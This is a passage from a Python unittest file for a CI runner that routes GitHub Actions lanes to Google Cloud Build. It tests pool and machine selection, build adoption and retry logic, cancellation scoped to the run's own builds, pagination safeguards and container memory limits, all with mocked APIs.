            with self.assertRaises(StopIteration):
                runner.forward(5432, "command-postgres", 5432)
            connect.assert_called_once_with(("command-postgres", 5432), timeout=30)
            self.assertEqual(
                thread.call_args_list,
                [
                    call(target=runner._pipe, args=(client, upstream), daemon=True),
                    call(target=runner._pipe, args=(upstream, client), daemon=True),
                ],
            )

    def test_protocol_memory_is_scoped_to_the_three_parallel_lanes(self):
        with (
            patch.object(runner, "decode_facts") as decode,
            patch.object(runner, "load_job") as load,
            patch.object(runner, "start_services", return_value=[]),
            patch.object(runner, "bound_protocol_memory") as bound,
        ):
            for job in POLICY.lanes:
                bound.reset_mock()
                decode.return_value = self.facts(job)
                # Even a PR-controlled workflow that sets this on every lane cannot opt in.
                load.return_value = WORKFLOW, {"env": {"CI_PROTOCOL_SHARD": "1"}}
                runner.cmd_services(Mock(facts_file=None))
                self.assertEqual(bound.called, job.startswith("protocol-check"), job)

    def test_protocol_limit_only_bounds_its_own_unlimited_container(self):
        host = "abcdef123456"
        info = {
            "Id": host + "a" * 52,
            "Config": {"Hostname": host},
            "State": {"Running": True},
            "HostConfig": {"Memory": 0},
        }
        with (
            patch.object(runner.socket, "gethostname", return_value=host),
            patch.object(runner, "docker", return_value=info) as docker,
            patch.object(runner.os, "sysconf", side_effect=[4194304, 4096]),
            patch.object(runner.shutil, "disk_usage"),
            patch.object(Path, "exists", return_value=True),
            patch.object(Path, "read_text") as read,
            redirect_stdout(io.StringIO()),
        ):
            budget = 12 * 1024**3
            read.side_effect = ["max", str(budget), "100"]
            runner.bound_protocol_memory()
            self.assertEqual(
                docker.call_args_list,
                [
                    call("GET", f"/containers/{host}/json"),
                    call(
                        "POST",
                        f"/containers/{info['Id']}/update",
                        {"Memory": budget, "MemorySwap": budget},
                    ),
                ],
            )
            docker.reset_mock()
            read.side_effect = ["2147483648", "100"]
            runner.bound_protocol_memory()
            docker.assert_not_called()
            read.side_effect = ["max", "max"]
            with patch.object(runner.os, "sysconf", side_effect=[4194304, 4096]):
                with self.assertRaisesRegex(runner.LaneError, "did not take effect"):
                    runner.bound_protocol_memory()
            docker.reset_mock()
            info["Id"] = "b" * 64
            read.side_effect = ["max"]
            with self.assertRaisesRegex(runner.LaneError, "identity mismatch"):
                runner.bound_protocol_memory()
            docker.assert_called_once_with("GET", f"/containers/{host}/json")

    def test_command_files_and_service_options(self):
        with tempfile.TemporaryDirectory() as temp:
            path = Path(temp, "env")
            path.write_text("A=1\nB<<EOF\nx\ny\nEOF\nC=a=b\n")
            self.assertEqual(runner.parse_command_file(path), {"A": "1", "B": "x\ny", "C": "a=b"})
        health = runner.parse_service_options(
            WORKFLOW["jobs"]["protocol-check"]["services"]["command-postgres"]["options"]
        )
        self.assertEqual(health["Retries"], 10)
        with self.assertRaises(runner.LaneError):
            runner.parse_service_options("--privileged true")

    def test_machines_match_github_runner_memory(self):
        # GitHub ubuntu-24.04: 4 CPUs, 16 GB. Build 56d19332 ran tsc out of heap on 8 GB.
        # Default-pool types the Cloud Build API accepts (E2_HIGHCPU_16 is rejected).
        default_pool_gb = {
            "E2_MEDIUM": 4,
            "E2_HIGHCPU_8": 8,
            "N1_HIGHCPU_8": 7,
            "E2_HIGHCPU_32": 32,
            "N1_HIGHCPU_32": 28,
        }
        self.assertIn(POLICY.fallback_machine_type, default_pool_gb)
        self.assertGreaterEqual(default_pool_gb[POLICY.fallback_machine_type], 16)
        self.assertEqual(POLICY.raw["worker_pool_machine_type"], "e2-standard-8")  # 8 CPUs, 32 GB
        config = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
        self.assertNotIn("NODE_OPTIONS", json.dumps(config))
        # Verdict reuses the already-pulled lane image (0s pull vs ~24s for cloud-sdk:slim)
        # and remains shell-only (no Python runtime assumption).
        verdict = next(step for step in config["steps"] if step["id"] == "verdict")
        self.assertEqual(verdict["name"], "${_LANE_IMAGE}")
        self.assertNotIn("python", " ".join(verdict["args"]))
        self.assertIn('test "$$conclusion" = success', verdict["args"][-1])

    def test_policy_identities_and_doc_exist(self):
        self.assertTrue((ROOT / POLICY.raw["doc"]).exists())
        self.assertTrue(
            re.fullmatch(r"group:?[^@\s]+@[^@\s]+|[^@\s]+@[^@\s]+", POLICY.developer_group)
        )
        self.assertEqual(POLICY.raw["default_mode"], "github")
        self.assertEqual(POLICY.raw["primary"], "github")

    def test_global_e2_highcpu_8_routing_guards_web_lanes_and_concurrency_cap(self):
        self.assertTrue(POLICY.global_pool_enabled)
        self.assertEqual(POLICY.global_pool_region, "global")
        self.assertEqual(POLICY.global_pool_machine_type, "E2_HIGHCPU_8")
        self.assertEqual(POLICY.global_pool_max_ongoing_builds, 10)
        self.assertEqual(
            set(POLICY.global_pool_lanes),
            {"repo-governance", "mcp-package-check", "integration-check"},
        )
        for regional_only in (
            "web-core-check",
            "web-targeted-check",
            "web-full-suite-check",
            "android-native-check",
            "protocol-check",
            "protocol-check-two",
            "protocol-check-three",
            "protocol-database-check",
            "protocol-database-check-two",
            "protocol-database-check-three",
            "protocol-database-check-four",
            "protocol-database-check-five",
            "protocol-database-check-six",
            "protocol-database-check-seven",
            "protocol-database-check-eight",
        ):
            self.assertNotIn(regional_only, POLICY.global_pool_lanes)

        config = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
        facts = cb.Facts("pull_request", "a" * 40, "b" * 40, "dev", "42", "c" * 40, POLICY.repository, {})
        lanes = [
            cb.Lane("repo-governance"),
            cb.Lane("mcp-package-check"),
            cb.Lane("protocol-check"),
            cb.Lane("web-core-check"),
        ]
        runs = cb.prepare(lanes, facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="1", run_attempt="1")

        # 9 ongoing builds on global -> only 1 global slot left; second lightweight lane
        # plus protocol-check and web-core-check land on regional hussh-ci-mirror.
        global_api = Mock()
        global_api.region = "global"
        global_api.ongoing.return_value = 9
        global_api.list_builds.return_value = []
        global_api.create.return_value = "g-1"
        global_api.for_region.side_effect = lambda r: global_api if r == "global" else None

        regional_api = Mock()
        regional_api.region = "us-central1"
        regional_api.pool_machine.return_value = "e2-standard-16"
        regional_api.list_builds.return_value = []
        regional_api.create.side_effect = ["r-1", "r-2", "r-3"]
        regional_api.for_region.side_effect = lambda r: global_api if r == "global" else regional_api

        cb.start_lanes(runs, regional_api, POLICY, config)
        self.assertEqual(runs[0].region, "global")
        self.assertEqual(runs[0].machine, "E2_HIGHCPU_8")
        self.assertEqual(runs[1].region, "us-central1")
        self.assertEqual(runs[1].machine, "e2-standard-16")
        self.assertEqual(runs[2].region, "us-central1")
        self.assertEqual(runs[2].machine, "e2-standard-16")
        self.assertEqual(runs[3].region, "us-central1")
        self.assertEqual(runs[3].machine, "e2-standard-16")
        global_body = global_api.create.call_args.args[0]
        self.assertEqual(global_body["options"]["machineType"], "E2_HIGHCPU_8")
        self.assertNotIn("pool", global_body["options"])
        self.assertIn("machine-E2_HIGHCPU_8", global_body["tags"])
        regional_body = regional_api.create.call_args_list[0].args[0]
        self.assertEqual(regional_body["options"]["pool"]["name"], POLICY.worker_pool)
        self.assertIn("machine-e2-standard-16", regional_body["tags"])

        # Dual-region attach/adopt BEFORE placement: even when global is full (10/10)
        # or global_pool_enabled is toggled off, an existing trusted build in global
        # is attached in-place and bound to run.region == "global" (zero duplicate submit).
        for policy_variant in (POLICY, replace(POLICY, global_pool_enabled=False)):
            dup_runs = cb.prepare(
                [cb.Lane("repo-governance")],
                facts,
                WORKFLOW,
                policy_variant,
                "cfg",
                origin="github",
                run_id="2",
                run_attempt="1",
            )
            existing_body = cb.build_body(
                policy_variant,
                config,
                dup_runs[0].payload,
                cb.lane_tags(dup_runs[0].lane, dup_runs[0].payload, dup_runs[0].key),
                dup_runs[0].timeout_minutes,
                use_global_pool=True,
            )
            existing_global = as_google_returns(existing_body, "g-existing", "WORKING")
            g_api = Mock()
            g_api.region = "global"
            g_api.ongoing.return_value = 10
            g_api.list_builds.return_value = [existing_global]
            g_api.for_region.side_effect = lambda r: g_api if r == "global" else None
            r_api = Mock()
            r_api.region = "us-central1"
            r_api.pool_machine.return_value = "e2-standard-16"
            r_api.list_builds.return_value = []
            r_api.for_region.side_effect = lambda r: g_api if r == "global" else r_api
            cb.start_lanes(dup_runs, r_api, policy_variant, config)
            self.assertEqual(dup_runs[0].action, "attach")
            self.assertEqual(dup_runs[0].build_id, "g-existing")
            self.assertEqual(dup_runs[0].region, "global")
            g_api.create.assert_not_called()
            r_api.create.assert_not_called()

        # Cloud Build lane runner propagates merge_group base_ref into CI_GOVERNANCE_BASE_REF.
        with tempfile.TemporaryDirectory() as tmp:
            mg_facts = {
                "event": "merge_group",
                "sha": "a" * 40,
                "base_sha": "b" * 40,
                "base_ref": "uat",
                "pr": "",
                "pr_head_sha": "",
                "repository": POLICY.repository,
                "job": "repo-governance",
                "shard": "",
                "needs": {},
            }
            gh = runner.github_context(mg_facts, Path(tmp) / "event.json")
            env = runner.default_env(gh, Path(tmp))
            self.assertEqual(env["CI_GOVERNANCE_BASE_REF"], "refs/heads/uat")

    def test_cross_region_retry_recomputes_target_and_prices_cleanly(self):
        import time
        import cloudbuild_spend as spend

        config = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
        facts = cb.Facts("pull_request", "a" * 40, "b" * 40, "dev", "42", "c" * 40, POLICY.repository, {})
        now = dt.datetime(2026, 12, 28, 1, 0, tzinfo=dt.UTC)
        timed_start = "2026-12-28T00:58:00Z"
        timed_finish = "2026-12-28T00:59:00Z"

        # Direction A: attached to global build -> TIMEOUT while global is full (10/10)
        # -> retry recomputes regional pool + e2-standard-16 and prices cleanly in cloudbuild_spend.
        runs_a = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="1", run_attempt="1"
        )
        g_existing = as_google_returns(
            cb.build_body(
                POLICY, config, runs_a[0].payload,
                cb.lane_tags(runs_a[0].lane, runs_a[0].payload, runs_a[0].key) + ["machine-E2_HIGHCPU_8"],
                runs_a[0].timeout_minutes, use_global_pool=True,
            ),
            "g-attach", "WORKING",
        )
        g_api_a = Mock()
        g_api_a.region = "global"
        g_api_a.ongoing.return_value = 10
        g_api_a.list_builds.return_value = [g_existing]
        g_api_a.get.return_value = {**g_existing, "status": "TIMEOUT"}
        g_api_a.for_region.side_effect = lambda r: g_api_a if r == "global" else None
        r_api_a = Mock()
        r_api_a.region = "us-central1"
        r_api_a.pool_machine.return_value = "e2-standard-16"
        r_api_a.list_builds.return_value = []
        r_api_a.create.return_value = "r-retry"
        r_api_a.get.return_value = {"id": "r-retry", "status": "SUCCESS"}
        r_api_a.for_region.side_effect = lambda r: g_api_a if r == "global" else r_api_a

        cb.start_lanes(runs_a, r_api_a, POLICY, config)
        self.assertEqual(runs_a[0].poll_region, "global")
        cb.wait_all(runs_a, r_api_a, replace(POLICY, poll_seconds=0), config, deadline=time.time() + 60, sleep=lambda _: None)
        self.assertEqual(runs_a[0].status, "SUCCESS")
        self.assertEqual(runs_a[0].region, "us-central1")
        self.assertEqual(runs_a[0].machine, "e2-standard-16")
        retried_a = r_api_a.create.call_args.args[0]
        self.assertEqual(retried_a["options"]["pool"]["name"], POLICY.worker_pool)
        self.assertIn("machine-e2-standard-16", retried_a["tags"])
        self.assertNotIn("machine-E2_HIGHCPU_8", retried_a["tags"])
        spend_api_a = Mock()
        spend_api_a.region = "us-central1"
        spend_api_a._build_page.return_value = {
            "builds": [{**retried_a, "id": "r-retry", "status": "SUCCESS", "startTime": timed_start, "finishTime": timed_finish}]
        }
        spend_g_empty = Mock()
        spend_g_empty.region = "global"
        spend_g_empty._build_page.return_value = {"builds": []}
        spend_api_a.for_region.side_effect = lambda r: spend_g_empty if r == "global" else spend_api_a
        report_a = spend.snapshot(spend_api_a, POLICY, now=now)
        self.assertAlmostEqual(report_a["estimated_usd"], 0.048, places=6)
        self.assertIsNone(report_a["uncertainty"])

        # Direction B: attached to regional build -> TIMEOUT while global has free slots (2/10)
        # -> retry recomputes global + E2_HIGHCPU_8 and prices cleanly at $0.0156/min.
        runs_b = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="2", run_attempt="1"
        )
        r_existing = as_google_returns(
            cb.build_body(
                POLICY, config, runs_b[0].payload,
                cb.lane_tags(runs_b[0].lane, runs_b[0].payload, runs_b[0].key) + ["machine-e2-standard-16"],
                runs_b[0].timeout_minutes, use_global_pool=False,
            ),
            "r-attach", "WORKING",
        )
        g_api_b = Mock()
        g_api_b.region = "global"
        g_api_b.ongoing.return_value = 2
        g_api_b.list_builds.return_value = []
        g_api_b.create.return_value = "g-retry"
        g_api_b.get.return_value = {"id": "g-retry", "status": "SUCCESS"}
        g_api_b.for_region.side_effect = lambda r: g_api_b if r == "global" else None
        r_api_b = Mock()
        r_api_b.region = "us-central1"
        r_api_b.pool_machine.return_value = "e2-standard-16"
        r_api_b.list_builds.return_value = [r_existing]
        r_api_b.get.return_value = {**r_existing, "status": "TIMEOUT"}
        r_api_b.for_region.side_effect = lambda r: g_api_b if r == "global" else r_api_b

        cb.start_lanes(runs_b, r_api_b, POLICY, config)
        self.assertEqual(runs_b[0].poll_region, "us-central1")
        cb.wait_all(runs_b, r_api_b, replace(POLICY, poll_seconds=0), config, deadline=time.time() + 60, sleep=lambda _: None)
        self.assertEqual(runs_b[0].status, "SUCCESS")
        self.assertEqual(runs_b[0].region, "global")
        self.assertEqual(runs_b[0].machine, "E2_HIGHCPU_8")
        retried_b = g_api_b.create.call_args.args[0]
        self.assertEqual(retried_b["options"]["machineType"], "E2_HIGHCPU_8")
        self.assertNotIn("pool", retried_b["options"])
        self.assertIn("machine-E2_HIGHCPU_8", retried_b["tags"])
        self.assertNotIn("machine-e2-standard-16", retried_b["tags"])
        spend_api_b = Mock()
        spend_api_b.region = "us-central1"
        spend_api_b._build_page.return_value = {"builds": []}
        spend_g_b = Mock()
        spend_g_b.region = "global"
        spend_g_b._build_page.return_value = {
            "builds": [{**retried_b, "id": "g-retry", "status": "SUCCESS", "startTime": timed_start, "finishTime": timed_finish}]
        }
        spend_api_b.for_region.side_effect = lambda r: spend_g_b if r == "global" else spend_api_b
        report_b = spend.snapshot(spend_api_b, POLICY, now=now)
        self.assertAlmostEqual(report_b["estimated_usd"], 0.0156, places=6)
        self.assertIsNone(report_b["uncertainty"])

    def test_single_global_client_and_failed_lookup_blocks_duplicate_submit(self):
        real_api = cb.CloudBuildApi(POLICY.project, POLICY.region, lambda: "token")
        first_global = real_api.for_region("global")
        second_global = real_api.for_region("global")
        self.assertIs(first_global, second_global)
        self.assertIs(first_global.for_region(POLICY.region), real_api)

        # Failed global lookup + empty regional lookup must NOT submit blindly.
        config = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
        facts = cb.Facts("pull_request", "a" * 40, "b" * 40, "dev", "42", "c" * 40, POLICY.repository, {})
        runs = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="3", run_attempt="1"
        )
        g_api = Mock()
        g_api.region = "global"
        g_api.ongoing.return_value = 0
        g_api.list_builds.side_effect = TimeoutError("global list down")
        r_api = Mock()
        r_api.region = "us-central1"
        r_api.pool_machine.return_value = "e2-standard-16"
        r_api.list_builds.return_value = []
        r_api.for_region.side_effect = lambda r: g_api if r == "global" else r_api
        with self.assertRaises(TimeoutError):
            cb.start_lanes(runs, r_api, POLICY, config)
        g_api.create.assert_not_called()
        r_api.create.assert_not_called()

    def test_decide_adoption_adopts_foreign_success_but_never_attaches_foreign_active(self):
        foreign_success = cb.BuildRecord(
            "b-ok", "SUCCESS", "2026-12-28T00:01:00Z", "1", "github", "999"
        )
        dev_success = cb.BuildRecord(
            "b-dev-ok", "SUCCESS", "2026-12-28T00:01:00Z", "", "dev", ""
        )
        foreign_active = cb.BuildRecord(
            "b-foreign-run", "WORKING", "2026-12-28T00:02:00Z", "1", "github", "999"
        )
        dev_active = cb.BuildRecord(
            "b-dev-run", "QUEUED", "2026-12-28T00:02:00Z", "", "dev", ""
        )
        own_active = cb.BuildRecord(
            "b-own-run", "WORKING", "2026-12-28T00:02:00Z", "1", "github", "101"
        )
        own_timeout = cb.BuildRecord(
            "b-own-to", "TIMEOUT", "2026-12-28T00:01:00Z", "1", "github", "101"
        )

        # Universal SUCCESS reuse across foreign GitHub runs and dev origins.
        self.assertEqual(
            cb.decide_adoption(
                [foreign_active, foreign_success],
                run_attempt="1",
                max_infra_retries=1,
                current_run_id="101",
            ).kind,
            "adopt",
        )
        self.assertEqual(
            cb.decide_adoption(
                [dev_success],
                run_attempt="1",
                max_infra_retries=1,
                current_run_id="101",
            ).kind,
            "adopt",
        )

        # Foreign ACTIVE (different GitHub run or unowned dev build) must NEVER attach and NEVER fall through to fail.
        for builds in ([foreign_active], [dev_active], [foreign_active, dev_active]):
            action = cb.decide_adoption(
                builds,
                run_attempt="1",
                max_infra_retries=1,
                current_run_id="101",
            )
            self.assertEqual(action.kind, "submit", builds)

        # Foreign ACTIVE alongside own TIMEOUT still retries cleanly rather than attaching or failing.
        self.assertEqual(
            cb.decide_adoption(
                [foreign_active, own_timeout],
                run_attempt="1",
                max_infra_retries=1,
                current_run_id="101",
            ).kind,
            "submit",
        )

        # Same-run ACTIVE attaches cleanly.
        own_action = cb.decide_adoption(
            [foreign_active, own_active],
            run_attempt="1",
            max_infra_retries=1,
            current_run_id="101",
        )
        self.assertEqual(own_action.kind, "attach")
        self.assertEqual(own_action.build_id, "b-own-run")

    def test_cmd_cancel_cancels_only_own_run_even_when_new_commit_pushed_to_same_pr(self):
        sha_old = "a" * 40
        sha_new = "b" * 40
        own_regional = {
            "id": "b-own-regional",
            "status": "WORKING",
            "tags": ["hussh-ci", "origin-github", "run-10-a1", "att-1", f"sha-{sha_old}", "pr-42"],
            "substitutions": {"_SHA": sha_old, "_PR": "42"},
        }
        own_global = {
            "id": "b-own-global",
            "status": "QUEUED",
            "tags": ["hussh-ci", "origin-github", "run-10-a1", "att-1", f"sha-{sha_old}", "pr-42"],
            "substitutions": {"_SHA": sha_old, "_PR": "42"},
        }
        # New commit pushed to the same PR #42 starts run 11; also include dev build, wrong attempt,
        # mismatched substitution, and already completed build — none may ever be cancelled by run 10.
        other_run_same_pr = {
            "id": "b-run11-same-pr",
            "status": "WORKING",
            "tags": ["hussh-ci", "origin-github", "run-11-a1", "att-1", f"sha-{sha_new}", "pr-42"],
            "substitutions": {"_SHA": sha_new, "_PR": "42"},
        }
        dev_build = {
            "id": "b-dev-build",
            "status": "WORKING",
            "tags": ["hussh-ci", "origin-dev", "run-10-a1", "att-1", f"sha-{sha_old}", "pr-42"],
            "substitutions": {"_SHA": sha_old, "_PR": "42"},
        }
        wrong_attempt = {
            "id": "b-wrong-attempt",
            "status": "WORKING",
            "tags": ["hussh-ci", "origin-github", "run-10-a1", "att-2", f"sha-{sha_old}", "pr-42"],
            "substitutions": {"_SHA": sha_old, "_PR": "42"},
        }
        mismatched_sub = {
            "id": "b-bad-sub",
            "status": "WORKING",
            "tags": ["hussh-ci", "origin-github", "run-10-a1", "att-1", f"sha-{sha_old}", "pr-42"],
            "substitutions": {"_SHA": sha_old, "_PR": "99"},
        }
        finished_build = {
            "id": "b-already-done",
            "status": "SUCCESS",
            "tags": ["hussh-ci", "origin-github", "run-10-a1", "att-1", f"sha-{sha_old}", "pr-42"],
            "substitutions": {"_SHA": sha_old, "_PR": "42"},
        }

        g_api = Mock()
        g_api.region = "global"
        g_api.list_builds.return_value = [own_global, other_run_same_pr, dev_build]
        r_api = Mock()
        r_api.region = "us-central1"
        r_api.list_builds.return_value = [own_regional, wrong_attempt, mismatched_sub, finished_build]
        r_api.for_region.side_effect = lambda r: g_api if r == "global" else r_api

        # Works cleanly with ZERO GH_TOKEN (no brittle GitHub active-runs heuristic needed).
        env = {
            "GITHUB_RUN_ID": "10",
            "GITHUB_RUN_ATTEMPT": "1",
        }
        with (
            patch.dict(os.environ, env, clear=True),
            patch.object(cb, "load_policy", return_value=POLICY),
            patch.object(cb, "gcloud_token", return_value=lambda: "gcp"),
            patch.object(cb, "CloudBuildApi", return_value=r_api),
            patch.object(cb, "github_get") as gh_mock,
            redirect_stdout(io.StringIO()),
        ):
            self.assertEqual(cb.cmd_cancel(None), 0)
        gh_mock.assert_not_called()
        r_api.cancel.assert_called_once_with("b-own-regional")
        g_api.cancel.assert_called_once_with("b-own-global")
        query = r_api.list_builds.call_args.args[0]
        self.assertIn('tags="run-10-a1"', query)
        self.assertIn('tags="att-1"', query)
        self.assertIn('tags="origin-github"', query)

        # If global inventory fails, no partial regional cancellation may occur.
        r_api.cancel.reset_mock()
        g_api.cancel.reset_mock()
        g_api.list_builds.side_effect = RuntimeError("global list truncated")
        with (
            patch.dict(os.environ, env, clear=True),
            patch.object(cb, "load_policy", return_value=POLICY),
            patch.object(cb, "gcloud_token", return_value=lambda: "gcp"),
            patch.object(cb, "CloudBuildApi", return_value=r_api),
            self.assertRaises(RuntimeError),
        ):
            cb.cmd_cancel(None)
        r_api.cancel.assert_not_called()
        g_api.cancel.assert_not_called()

    def test_list_builds_paginates_next_page_token_and_fails_safe_on_truncation(self):
        page1 = {
            "builds": [{"id": f"old-{i}", "status": "FAILURE"} for i in range(50)],
            "nextPageToken": "tok-page-2",
        }
        page2 = {
            "builds": [
                {"id": "old-49", "status": "FAILURE"},
                {"id": "live-51", "status": "WORKING"},
                {"id": "ok-52", "status": "SUCCESS"},
            ]
        }
        seen_urls = []

        def fake_open(request):
            seen_urls.append(request.full_url)
            payload = page2 if "pageToken=tok-page-2" in request.full_url else page1
            return io.BytesIO(json.dumps(payload).encode())

        api = cb.CloudBuildApi(POLICY.project, POLICY.region, lambda: "token", fake_open)
        builds = api.list_builds('tags="ck-test"', page_size=50)
        self.assertEqual(len(seen_urls), 2)
        self.assertEqual(len(builds), 52)
        self.assertEqual(builds[-2]["id"], "live-51")
        self.assertEqual(builds[-1]["id"], "ok-52")

        # Exceeding max_pages must fail safe with RuntimeError rather than silently truncating.
        counter = {"n": 0}

        def endless_open(request):
            counter["n"] += 1
            return io.BytesIO(
                json.dumps(
                    {
                        "builds": [{"id": f"b-{counter['n']}", "status": "FAILURE"}],
                        "nextPageToken": f"tok-{counter['n']}",
                    }
                ).encode()
            )

        api_trunc = cb.CloudBuildApi(POLICY.project, POLICY.region, lambda: "token", endless_open)
        with self.assertRaises(RuntimeError):
            api_trunc.list_builds('tags="ck-test"', page_size=50, max_pages=3)

        # Repeated nextPageToken must also raise RuntimeError instead of looping.
        def loop_open(request):
            return io.BytesIO(
                json.dumps({"builds": [{"id": "b-loop"}], "nextPageToken": "same-tok"}).encode()
            )

        api_loop = cb.CloudBuildApi(POLICY.project, POLICY.region, lambda: "token", loop_open)
        with self.assertRaises(RuntimeError):
            api_loop.list_builds('tags="ck-test"', page_size=50, max_pages=5)

    def test_two_coordinators_on_same_key_never_attach_or_duplicate_retry_with_barrier(self):
        import threading
        import time

        config = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
        facts = cb.Facts("pull_request", "a" * 40, "b" * 40, "dev", "42", "c" * 40, POLICY.repository, {})

        # Part A: Two distinct GitHub runs on the same cache key NEVER attach to each other's
        # ACTIVE build, while a third run adopts a completed SUCCESS build across runs/regions.
        c1_runs = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="101", run_attempt="1"
        )
        c2_runs = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="102", run_attempt="1"
        )
        c3_runs = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="103", run_attempt="1"
        )
        lock = threading.Lock()
        global_builds: dict[str, dict] = {}
        regional_builds: dict[str, dict] = {}

        def make_apis():
            g_api = Mock()
            g_api.region = "global"
            g_api.ongoing.return_value = 0

            def g_list(_expr):
                with lock:
                    return [dict(b) for b in global_builds.values()]

            def g_create(body):
                with lock:
                    bid = f"g-own-{len(global_builds) + 1}"
                    rec = as_google_returns(body, bid, "WORKING")
                    rec["createTime"] = f"2026-12-28T00:0{len(global_builds) + 1}:00Z"
                    global_builds[bid] = rec
                    return bid

            g_api.list_builds.side_effect = g_list
            g_api.create.side_effect = g_create
            g_api.get.side_effect = lambda bid: dict(global_builds[bid])
            g_api.for_region.side_effect = lambda r: g_api if r == "global" else None

            r_api = Mock()
            r_api.region = "us-central1"
            r_api.pool_machine.return_value = "e2-standard-16"
            r_api.list_builds.side_effect = lambda _expr: [dict(b) for b in regional_builds.values()]
            r_api.for_region.side_effect = lambda r: g_api if r == "global" else r_api
            return r_api, g_api

        r_api_a, _ = make_apis()
        cb.start_lanes(c1_runs, r_api_a, POLICY, config)
        cb.start_lanes(c2_runs, r_api_a, POLICY, config)
        self.assertEqual(c1_runs[0].action, "submit")
        self.assertEqual(c2_runs[0].action, "submit")
        self.assertNotEqual(c1_runs[0].build_id, c2_runs[0].build_id)
        self.assertEqual(c1_runs[0].owner_run_id, "101")
        self.assertEqual(c2_runs[0].owner_run_id, "102")

        global_builds[c1_runs[0].build_id]["status"] = "SUCCESS"
        cb.start_lanes(c3_runs, r_api_a, POLICY, config)
        self.assertEqual(c3_runs[0].action, "adopt")
        self.assertEqual(c3_runs[0].build_id, c1_runs[0].build_id)

        # Part B: Synchronized threading.Barrier owner + follower race on a TIMEOUT build.
        # Verify BOTH terminal outcomes (SUCCESS and FAILURE): only the owner submits 1 retry;
        # the follower never calls create() and honors the owner's replacement across regions.
        for final_status in ("SUCCESS", "FAILURE"):
            with self.subTest(final_status=final_status):
                owner_run = cb.prepare(
                    [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="201", run_attempt="1"
                )[0]
                follower_run = cb.prepare(
                    [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="202", run_attempt="1"
                )[0]
                shared_body = cb.build_body(
                    POLICY,
                    config,
                    owner_run.payload,
                    cb.lane_tags(owner_run.lane, owner_run.payload, owner_run.key) + ["machine-E2_HIGHCPU_8"],
                    owner_run.timeout_minutes,
                    use_global_pool=True,
                )
                shared_timeout = as_google_returns(shared_body, "g-shared-to", "TIMEOUT")
                shared_timeout["createTime"] = "2026-12-28T00:00:00Z"

                for run_obj, action_name in ((owner_run, "submit"), (follower_run, "attach")):
                    run_obj.build_id = "g-shared-to"
                    run_obj.region = "global"
                    run_obj.poll_region = "global"
                    run_obj.regional_machine = "e2-standard-16"
                    run_obj.status = "WORKING"
                    run_obj.owner_run_id = "201"
                    run_obj.attempts = [(action_name, dict(shared_timeout, status="WORKING"))]
                    run_obj.attempt_targets = [("global", "E2_HIGHCPU_8" if action_name == "submit" else None)]

                state_lock = threading.Lock()
                g_store = {"g-shared-to": dict(shared_timeout)}
                r_store: dict[str, dict] = {}
                created: list[str] = []
                barrier = threading.Barrier(2, timeout=5)
                owner_created = threading.Event()

                def build_pair():
                    g_client = Mock()
                    g_client.region = "global"
                    g_client.ongoing.return_value = 10  # Forces owner retry onto us-central1.
                    g_client.list_builds.side_effect = lambda _expr: [dict(v) for v in g_store.values()]

                    def g_get(bid):
                        barrier.wait()
                        with state_lock:
                            return dict(g_store[bid])

                    g_client.get.side_effect = g_get
                    g_client.for_region.side_effect = lambda r: g_client if r == "global" else None

                    r_client = Mock()
                    r_client.region = "us-central1"
                    r_client.pool_machine.return_value = "e2-standard-16"

                    def r_list(_expr):
                        with state_lock:
                            return [dict(v) for v in r_store.values()]

                    def r_create(body):
                        with state_lock:
                            bid = f"r-owner-retry-{len(created) + 1}"
                            created.append(bid)
                            rec = as_google_returns(body, bid, "WORKING")
                            rec["createTime"] = "2026-12-28T00:05:00Z"
                            r_store[bid] = rec
                        owner_created.set()
                        return bid

                    def r_get(bid):
                        with state_lock:
                            r_store[bid]["status"] = final_status
                            return dict(r_store[bid])

                    r_client.list_builds.side_effect = r_list
                    r_client.create.side_effect = r_create
                    r_client.get.side_effect = r_get
                    r_client.for_region.side_effect = lambda r: g_client if r == "global" else r_client
                    return r_client, g_client

                r1, g1 = build_pair()
                r2, g2 = build_pair()
                errors: list[BaseException] = []

                def run_wait(lane_run, r_client, is_follower):
                    try:
                        def step_sleep(_sec):
                            if is_follower and lane_run.infra_attempts > 0:
                                owner_created.wait(timeout=2)

                        cb.wait_all(
                            [lane_run],
                            r_client,
                            replace(POLICY, poll_seconds=0, max_infra_retries=1),
                            config,
                            deadline=time.time() + 10,
                            sleep=step_sleep,
                        )
                    except BaseException as exc:  # noqa: BLE001
                        errors.append(exc)

                t1 = threading.Thread(target=run_wait, args=(owner_run, r1, False))
                t2 = threading.Thread(target=run_wait, args=(follower_run, r2, True))
                t1.start()
                t2.start()
                t1.join(timeout=10)
                t2.join(timeout=10)
                self.assertEqual(errors, [])
                self.assertEqual(created, ["r-owner-retry-1"])
                self.assertEqual(r1.create.call_count, 1)
                r2.create.assert_not_called()
                g1.create.assert_not_called()
                g2.create.assert_not_called()
                self.assertEqual(owner_run.build_id, "r-owner-retry-1")
                self.assertEqual(follower_run.build_id, "r-owner-retry-1")
                self.assertEqual(owner_run.status, final_status)
                self.assertEqual(follower_run.status, final_status)
                self.assertEqual(follower_run.poll_region, "us-central1")

    def test_wait_all_honors_already_failed_replacement_without_resubmitting(self):
        import time

        config = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
        facts = cb.Facts("pull_request", "a" * 40, "b" * 40, "dev", "42", "c" * 40, POLICY.repository, {})
        run_obj = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="301", run_attempt="1"
        )[0]
        base_body = cb.build_body(
            POLICY,
            config,
            run_obj.payload,
